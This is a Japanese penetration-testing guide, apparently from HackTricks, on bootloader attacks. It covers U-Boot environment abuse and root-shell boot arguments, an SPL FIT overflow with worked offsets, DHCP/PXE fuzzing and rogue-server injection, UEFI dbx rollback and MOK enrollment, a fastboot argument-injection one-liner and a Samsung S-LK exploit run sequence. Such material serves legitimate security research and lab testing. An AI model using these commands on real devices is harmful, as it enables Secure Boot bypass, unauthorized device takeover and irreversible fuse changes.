# <span class="translation-source-anchor" id="bootloader-testing"></span>ブートローダーのテスト

{{#include ../../banners/hacktricks-training.md}}

以下の手順は、デバイスの起動設定を変更し、U-BootやUEFI系ローダーなどのブートローダーをテストする際に推奨されます。初期段階でのコード実行、署名／ロールバック保護の評価、リカバリーパスやネットワークブートパスの悪用に重点を置きます。

関連項目：bl2_extのパッチ適用によるMediaTekセキュアブートのバイパス：

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## <span class="translation-source-anchor" id="u-boot-quick-wins-and-environment-abuse"></span>U-Bootですぐに試せる手法と環境変数の悪用

1. インタープリターシェルにアクセスする
   - 起動中に、既知の中断キー（多くの場合、任意のキー、0、スペース、またはボード固有の「マジック」シーケンス）を`bootcmd`の実行前に押すと、U-Bootプロンプトが表示されます。<sup>[[1]](#references)</sup>

2. 起動状態と変数を調べる
   - 便利なコマンド：
     - `printenv`（環境変数を表示）
     - `bdinfo`（ボード情報、メモリアドレス）
     - `help bootm; help booti; help bootz`（サポートされているカーネル起動方式）
     - `help ext4load; help fatload; help tftpboot`（利用可能なローダー）

3. 起動引数を変更してルートシェルを取得する
   - `init=/bin/sh`を追加すると、通常のinitの代わりにカーネルがシェルを起動します。
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. TFTPサーバーからネットワークブートする
   - ネットワークを設定し、LANからカーネル／FITイメージを取得します。
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. 環境変数を使って変更を永続化する
   - 環境変数の保存領域が書き込み保護されていない場合、制御を永続化できます。
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - フォールバック経路に影響する`bootcount`、`bootlimit`、`altbootcmd`、`boot_targets`などの変数を確認します。設定ミスがあると、繰り返しシェルに割り込める可能性があります。

6. デバッグ機能や安全でない機能を確認する
   - 次の項目を確認します。`bootdelay` > 0、`autoboot`が無効、制限のない`usb start; fatload usb 0:1 ...`、シリアル経由で`loady`/`loads`を実行できる、信頼できないメディアから`env import`できる、署名を検証せずにカーネル／RAMディスクを読み込める。

7. U-Bootイメージ／検証のテスト
   - プラットフォームがFITイメージによるセキュアブート／検証済みブートを謳っている場合は、署名なしのイメージと改ざんしたイメージの両方を試します。
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE`がない場合や、従来の`verify=n`動作では、任意のペイロードを起動できることがよくあります。
   - 単純な許可／拒否の結果だけで判断しないでください。最近のFIT研究では、検証経路自体が認証前攻撃の対象領域になり得ることが示されました。外部保存されたFITデータ（`data-offset`、`data-position`、`data-size`）、署名付き設定の選択、`loadables`、オーバーレイ／`extra-conf`の処理を負のテストで検証してください。
   - 対応するソースツリーがある場合は、実機に触れる前に`test/vboot/vboot_test.sh`を使うと、U-Boot sandboxでFIT検証の動作をすばやく再現できます。<sup>[[10]](#references)</sup>

8. Standard Boot（`bootstd`）、`extlinux`、スクリプトによるブートフロー
   - 最新のU-Bootビルドでは、`bootcmd`は単にStandard Bootを呼び出すラッパーであることがよくあります。そのため、表示される環境設定に問題がなさそうに見えても、書き込み可能なメディア、PXE、SPIフラッシュが実際の信頼境界になる可能性があります。
   - `extlinux`ブートメソッドは`/`および`/boot`の下にある`extlinux/extlinux.conf`を検索します。スクリプトブートメソッドは、まず`boot.scr.uimg`を検索し、次に`boot.scr`を検索します。ネットワークブートでは、スクリプトのファイル名を`boot_script_dhcp`から取得する場合があります。
   - トリアージに役立つコマンド：
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - テストすべき悪用ケース：`boot_targets`で優先順位の高い、攻撃者が制御するUSB／SDメディア、書き込み可能な`/boot/extlinux/extlinux.conf`、不正なTFTPサーバーからの`boot.scr`の供給、または`script_offset_f`を介したSPI上のスクリプト実行。
   - プラットフォームがFIT検証に依存している場合は、イメージ単位だけでなく設定単位でも設定に署名されていることを確認してください。`required-mode=all`は、必須キーのうちいずれか1つを受け入れるよりも強固です。

### <span class="translation-source-anchor" id="spl-external-fit-data-copied-before-verification"></span>検証前にコピーされるSPLの外部FITデータ

SPLでFITを読み込む場合、設定署名が完全でも、外部ペイロードのメタデータが安全になるわけではありません。U-Bootは`data-position`、`data-offset`、`data-size`を署名対象の設定プロパティから除外しています。影響を受ける`load_simple_fit()`の処理経路では、SPLはこれらのフィールドから読み込み元のオフセットとコピー長を算出し、イメージハッシュを確認する**前に** `info->read()`呼び出します。したがって、細工したFITを使えば、書き込み可能なブートメディアから署名を偽造せずにRAMを上書きできます。通常、署名済みの`load`プロパティによって宛先が固定されます。まず、コピーサイズを過大にしたとき、そのアドレスからスタックやその他の制御データまで到達できるかを確認してください。<sup>[[15]](#references)[[16]](#references)</sup>

フラッシュ読み込みだと思い込まず、ボードで実際に使われるローダーとメモリマップを追跡してください。実証されたRAMローダーは`spl_ram_load_read()`と`memcpy()`に到達しました。呼び出し箇所で`fit_offset`と、読み込み側が加算するFITベースアドレス、ローダーのブロック長（`spl_get_bl_len(info)`）、フォーク固有のアラインメントがあればその値、算出された`read_offset`と転送`size`、宛先の`src_ptr`、保存されたリターンアドレスの位置を記録してください。連続したマップ済みソース領域が必要なコピー距離をカバーするか、宛先と重なるか、またソース位置のバイト列から攻撃者が制御するFITデータ内を指すポインターを生成できるかを確認してください。完全なポインターではローダーのアラインメント制約を満たせない場合は、一般的な[リターンアドレスの部分上書き手法](../../binary-exploitation/stack-overflow/ret2win/)を適用できます。<sup>[[16]](#references)</sup>

研究者らの32ビットAST2600テストビルドでは、`src_ptr`は`0x80001000`で、`memcpy`の保存されたリターンアドレスは`0x902ffe24`にありました。OpenBMCのスタック配置およびアラインメント用ヘルパーを適用した上流ビルドが使われました。RAMリーダーはFITベースとして`0x10000`を加算し、これらのヘルパーはソースオフセットを`ARCH_DMA_MINALIGN`（64バイト）単位で切り下げました。`0x902fffe4`にある有効なリトルエンディアンポインターと、1バイト手前で終わるコピーを使うことで、保存されたリターンアドレスの下位3バイトだけを変更し、既知の上位ゼロバイトを保ちました。一方、上流のRAMローダーではブロック長に1バイトを使うため、この64バイトアラインメントと部分上書きの回避策は、SPL全般に必要なものではありません。ビルドごとにアドレス、ローダーのブロック長、コピー範囲を改めて算出してください。以下の元の計算では、`fit_offset`はRAMリーダーによる実効的なFITベースの加算を指し、必ずしも`load_simple_fit()`に渡される引数を指すわけではありません。<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

上流の修正では、`info->read()`の前に、生の`data-size`と**ブロック境界に合わせた**転送サイズの両方に上限を設けています。オーバーレイの経路では実際のバッファ容量を渡しますが、ほかの呼び出し元は`CONFIG_SYS_BOOTM_LEN`を使用します。これは緩やかな上限にすぎず、転送先にその容量分の空きメモリがあることを保証するものではありません。ベンダーフォークを評価する際は、これらのチェックが存在することを確認し、許可されるコピー範囲を、ボードの実際のSPLスタックおよび予約領域と照らし合わせてください。<sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="network-boot-surface-dhcppxe-and-rogue-servers"></span>ネットワークブートの攻撃対象領域（DHCP/PXE）と不正サーバー

9. PXE/DHCPパラメーターのファジング
   - U-Bootの従来型BOOTP/DHCP処理には、メモリ安全性に関する問題がありました。たとえばCVE‑2024‑42040は、細工されたDHCP応答によってメモリが漏えいし、U-Bootのメモリ内のバイト列がネットワーク経由で漏れる可能性を説明しています。<sup>[[4]](#references)</sup>DHCP/PXEのコードパスに、長すぎる値やエッジケースの値（オプション67のブートファイル名、ベンダーオプション、file/servernameフィールド）を与えてテストし、ハングや情報漏えいが起きないか確認してください。
   - ネットワークブート時にブートパラメーターへ負荷をかける、Scapyの最小限のコード例：
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - PXEのファイル名フィールドが、OS側のプロビジョニングスクリプトへ引き継がれる際、サニタイズされずにシェルやローダーの処理に渡されないかも確認してください。

10. 不正なDHCPサーバーによるコマンドインジェクションのテスト
   - 不正なDHCP/PXEサービスをセットアップし、ファイル名またはオプションのフィールドに文字を注入して、ブートチェーンの後続段階にあるコマンドインタープリターへ到達できるか試してください。MetasploitのDHCP補助モジュール、`dnsmasq`、または独自のScapyスクリプトが有効です。まずラボのネットワークを隔離してください。

## <span class="translation-source-anchor" id="soc-rom-recovery-modes-that-override-normal-boot"></span>通常のブートを上書きするSoC ROMリカバリーモード

多くのSoCには、フラッシュイメージが無効でもUSB/UART経由でコードを受け付けるBootROMの「ローダー」モードがあります。セキュアブートのヒューズが未書き込みの場合、ブートチェーンのごく初期段階で任意コードを実行できる可能性があります。

- NXP i.MX（シリアルダウンロードモード）
  - ツール：`uuu`（mfgtools3）または`imx-usb-loader`。
  - 例：`imx-usb-loader u-boot.imx`を実行すると、カスタムU-BootをRAMに転送して実行できます。
- Allwinner（FEL）
  - ツール：`sunxi-fel`。
  - 例：`sunxi-fel -v uboot u-boot-sunxi-with-spl.bin`、または`sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`。
- Rockchip（MaskROM）
  - ツール：`rkdeveloptool`。
  - 例：`rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin`を実行してローダーを転送し、カスタムU-Bootをアップロードします。

デバイスのセキュアブート用eFuse/OTPが書き込まれているか評価してください。書き込まれていない場合、BootROMのダウンロードモードは、最初のステージのペイロードをSRAM/DRAMから直接実行することで、上位層の検証（U-Boot、カーネル、rootfs）を回避できることがよくあります。

## <span class="translation-source-anchor" id="uefipc-class-bootloaders-quick-checks"></span>UEFI/PCクラスのブートローダー：簡易チェック

11. ESPの改ざん、ロールバック、鍵登録のテスト
   - EFIシステムパーティション（ESP）をマウントし、ローダーのコンポーネントを確認します：`EFI/Microsoft/Boot/bootmgfw.efi`、`EFI/BOOT/BOOTX64.efi`、`EFI/ubuntu/shimx64.efi`、`grubx64.efi`、ベンダーのロゴパス。
   - 可能であれば、OSからセキュアブートの状態と鍵データベースをダンプします：
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - プラットフォームがセットアップモードである場合、認証なしの鍵登録を受け付ける場合、またはテスト用／デフォルトのプラットフォーム鍵（PKfailクラス）が組み込まれている場合、ローカル管理者や物理的な攻撃者は独自のKEK/dbを登録し、セキュアブートを「有効」に見せたまま任意のEFIバイナリを起動できます。<sup>[[3]](#references)</sup>
   - セキュアブートの失効リスト（dbx）が最新でない場合、ダウングレードしたブートコンポーネントや既知の脆弱性を持つ署名済みコンポーネントでの起動を試します。プラットフォームが古いshimやブートマネージャーをまだ信頼している場合、ESPから独自のカーネルや`grub.cfg`を読み込んで、永続化できることがよくあります。
   - Windowsでは、ファームウェアの`dbx`に`Microsoft Windows Production PCA 2011`署名者が登録されていない場合、パッチ適用済みのホストでも脆弱な署名済みブートマネージャーを受け入れることがあります。BlackXで確認されたように。<sup>[[13]](#references)[[14]](#references)</sup>Baton Drop型のバイパスでは、攻撃者のMOKを登録できます。その後、正規のshimが、以降の起動時にその鍵で署名されたEFIペイロードを読み込めます。<sup>[[12]](#references)[[13]](#references)</sup>後から古いWindows署名者を失効させても、登録済みのMOKは削除されません。そのため、そのshimが引き続き信頼されていれば、shimベースの経路は永続化する可能性があります。<sup>[[12]](#references)</sup>
   - 認可されたUEFIマシンでこのロールバック経路をテストする前に、Windowsの更新履歴だけでなく、**ファームウェアで実際に有効な失効状態**を確認してください。<sup>[[13]](#references)[[14]](#references)</sup>Microsoftは、`dbx`内の2011署名者を確認するための、読み取り専用の管理者権限付きPowerShellチェックを提示しています：<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False`は手がかりにすぎません。復旧可能なラボ環境で、対象の署名済みブートコンポーネントとその他の失効状態を確認してください。<sup>[[12]](#references)[[14]](#references)</sup>保留中のレジストリ更新や期限切れの署名証明書は、`dbx`の失効が完了したことと同じではありません。<sup>[[13]](#references)[[14]](#references)</sup>

12. 古いshim／SBAT／dbx失効のテスト
   - 失効情報が古い場合、古いMicrosoft署名済みshimやベンダー独自の派生版が、BYOVD型のブートキット経路として依然機能することがあります。隔離されたラボ環境で、過去に脆弱性があったshimをESPに配置し、独自の`grubx64.efi`またはカーネルをチェーンロードできるか試します。<sup>[[11]](#references)</sup>
   - 迅速なトリアージ：
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - 失効リストに載っているにもかかわらずshimが実行される場合、ファームウェア／OSの`dbx`更新が古いか、上流のSBAT保護を継承していない派生ローダーを信頼しています。

13. ブートロゴの解析バグ（LogoFAILクラス）
   - 複数のOEM／IBVファームウェアには、ブートロゴを処理するDXEの画像解析の脆弱性がありました。攻撃者がベンダー固有のパス（例：`\EFI\<vendor>\logo\*.bmp`）に細工した画像をESPへ配置して再起動できる場合、セキュアブートが有効でも、ブートの初期段階でコードが実行される可能性があります。プラットフォームがユーザー提供のロゴを受け入れるか、またOSからこれらのパスに書き込めるかをテストします。<sup>[[2]](#references)</sup>


## <span class="translation-source-anchor" id="androidqualcomm-abl--gbl-android-16-trust-gaps"></span>Android／Qualcomm ABL＋GBL（Android 16）の信頼性のギャップ

QualcommのABLが**汎用ブートローダーライブラリ（GBL）** を読み込むAndroid 16搭載デバイスでは、ABLが`efisp`パーティションから読み込むUEFIアプリを**認証**するか確認してください。ABLがUEFIアプリの**存在**だけを確認し、署名を検証しない場合、`efisp`への書き込みプリミティブにより、起動時に**OS起動前の未署名コード実行**が可能になります。<sup>[[6]](#references)[[7]](#references)</sup>

実践的な確認方法と悪用経路：

- **efisp 書き込みプリミティブ**：カスタム UEFI アプリを `efisp` に書き込む手段が必要です（root／特権サービス、OEM アプリのバグ、リカバリー／fastboot 経路）。これがなければ、GBL の読み込み時の隙間に直接到達することはできません。<sup>[[6]](#references)</sup>
- **fastboot OEM 引数インジェクション**（ABL のバグ）：一部のビルドでは、`fastboot oem set-gpu-preemption` に追加トークンを渡すと、それらがカーネルコマンドラインに追加されます。これを利用して SELinux を permissive にし、保護されたパーティションへの書き込みを可能にできます：
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  デバイスにパッチが適用されている場合、このコマンドは追加引数を拒否するはずです。<sup>[[5]](#references)[[6]](#references)</sup>
- **永続フラグを使ったブートローダーのアンロック**：ブート段階のペイロードで永続的なアンロックフラグ（例：`is_unlocked=1`、`is_unlocked_critical=1`）を書き換えれば、OEM サーバーや承認の制限なしに `fastboot oem unlock` をエミュレートできます。次回の再起動後もこの状態変更は維持されます。<sup>[[6]](#references)</sup>

防御／トリアージに関する注意事項：

- ABL が `efisp` からの GBL／UEFI ペイロードに対して署名検証を行うか確認してください。行わない場合は、`efisp` を高リスクの永続化攻撃面として扱ってください。
- ABL の fastboot OEM ハンドラーにパッチが適用され、**引数の数を検証**して追加トークンを拒否するようになっているか確認してください。<sup>[[8]](#references)[[9]](#references)</sup>

## <span class="translation-source-anchor" id="samsung-s-lk-compressed-download-callback-overwrite-and-key2-fusing"></span>Samsung S-LKの圧縮ダウンロードコールバックの上書きとKEY2のヒューズ設定

S-LK PoCは、Exynos `s5e8825`および`s5e9925`向けにこのローカルUSB経路を実装しています。モデル名だけでは互換性を確認できません。<sup>[[17]](#references)</sup>Odinダウンロードプロトコルを通じてローダーをステージングし、圧縮ダウンロードの出力を進めてUSB応答コールバックに到達できる状態にし、そのコールバックをステージングしたコード内のポインターで置き換えます。<sup>[[19]](#references)</sup>リゾルバーは、コールバック、バッファーレイアウト、ブロックI/Oルーチン、実行可能マッピングを提供されたLKイメージから導き出し、想定外のレイアウトを拒否しますが、デバイスが同じイメージを実行しているかどうかは確認できません。<sup>[[18]](#references)</sup>未ヒューズのBootROMダウンロード経路とは異なり、この方法では、まず実行中のブートローダー内でコード実行を獲得し、その後に信頼状態を変更します。<sup>[[19]](#references)[[21]](#references)</sup>

一致する純正ブートローダーアーカイブとデバイスのPITを、`sign_bl.py`が要求する署名用素材とともに使用します。<sup>[[20]](#references)</sup>署名ツールは、書き換え済みの出力を書き込む前にBL/PITの製品IDとパーティションサイズを確認します。<sup>[[20]](#references)</sup>署名ワークフローを使う前に、リポジトリのRust製Android再署名ツールをCargoでビルドしてください。<sup>[[17]](#references)</sup>ビルドスクリプトはオフセットリゾルバーを実行し、ローダー用にブートローダーとPITをパッケージ化します。別のビルドのオフセットやバンドルを再利用しないでください。<sup>[[22]](#references)</sup>Odinモードの端末にlibusbでアクセスできる状態で、手順は次のとおりです。<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

ローダーはバンドルとPITのマッピングを検証し、OTPサービスを呼び出してSecure Boot KEY2を書き込み、有効化してから、LKのブロックI/Oルーチンを通じてブートローダーイメージとPITを書き込み、読み戻したデータのハッシュを検証します。<sup>[[21]](#references)</sup>**ヒューズの設定は書き込みより先に行われます**。そのため、後続の書き込みエラーによって、対応するイメージ一式が揃わないまま信頼状態が変更されるおそれがあります。<sup>[[21]](#references)</sup>これは復旧可能性に注意を要するブートチェーン操作として扱い、他のSamsungプラットフォーム向けの汎用的なロック解除手段として使わないでください。<sup>[[17]](#references)[[21]](#references)</sup>

## <span class="translation-source-anchor" id="hardware-caution"></span>ハードウェアに関する注意

初期ブート中に SPI／NAND フラッシュを操作する際（例：読み取りを回避するためにピンを接地する場合）は慎重に行い、必ずフラッシュのデータシートを確認してください。短絡のタイミングを誤ると、デバイスやプログラマーが破損するおそれがあります。

## <span class="translation-source-anchor" id="notes-and-additional-tips"></span>注記と補足情報

- `env export -t ${loadaddr}` と `env import -t ${loadaddr}` を試すと、環境変数のデータを RAM とストレージ間で移動できます。一部のプラットフォームでは、認証なしでリムーバブルメディアから環境変数をインポートできます。
- `extlinux.conf` を使って起動する Linux ベースのシステムで永続化するには、署名チェックが強制されていない場合、ブートパーティション上の `APPEND` 行を変更して（`init=/bin/sh` または `rd.break` を挿入するなど）、十分なことがよくあります。
- 対象がデュアルスロット／A/B アップデートを使用している場合は、ブートローダー自体の外側にあるアップデーター固有の信頼性の隙間を見落とさないよう、[ファームウェア解析の概要](README.md)にあるアンチロールバックおよびスロット不整合の手法を確認してください。
- ユーザーランドに `fw_printenv/fw_setenv` がある場合は、`/etc/fw_env.config` が実際の環境変数ストレージと一致しているか確認してください。オフセットの設定を誤ると、別の MTD 領域を読み書きしてしまいます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ファームウェアセキュリティテスト手法](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [LogoFAIL の発見：システム起動時の画像解析に潜む危険性](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail：信頼されていないプラットフォームキーが UEFI エコシステムのセキュアブートを脅かす](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 の詳細](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [先手を打たれた：サニタイズされていない2つの文字列による Xiaomi のアンロック](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite の GBL エクスプロイトにより、攻撃者がブートローダーをアンロック可能に](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [汎用ブートローダー（GBL）のアーキテクチャ](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg：信頼されていない入力がカーネルコマンドラインに伝播する問題を修正](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg：set-hw-fence-value コマンドのチェックを追加](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [起動不能：U-Boot の FIT 署名検証を破る](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [脆弱性ノート VU#616257 - Microsoft署名済みUEFI shimブートローダーにおけるセキュアブート回避の脆弱性](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFIブートキット：神話が事実と判明](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX：BlackLotusに似たUEFIブートキット](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [セキュアブートの変更に伴うWindows Boot Managerの失効を管理する方法](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Bootのパッチ：読み込み前に外部データのサイズを制限する](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [隠れた恩恵：U-Boot SPLにおける署名検証の回避](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: S-LK向けの署名なしコードの読み込み](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LKプラットフォームのオフセット解決ツール](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odinローダーとヒューズドライバー](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LKブートローダーとPIT署名のワークフロー](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LKローダーのペイロード](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LKローダーのビルドスクリプト](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
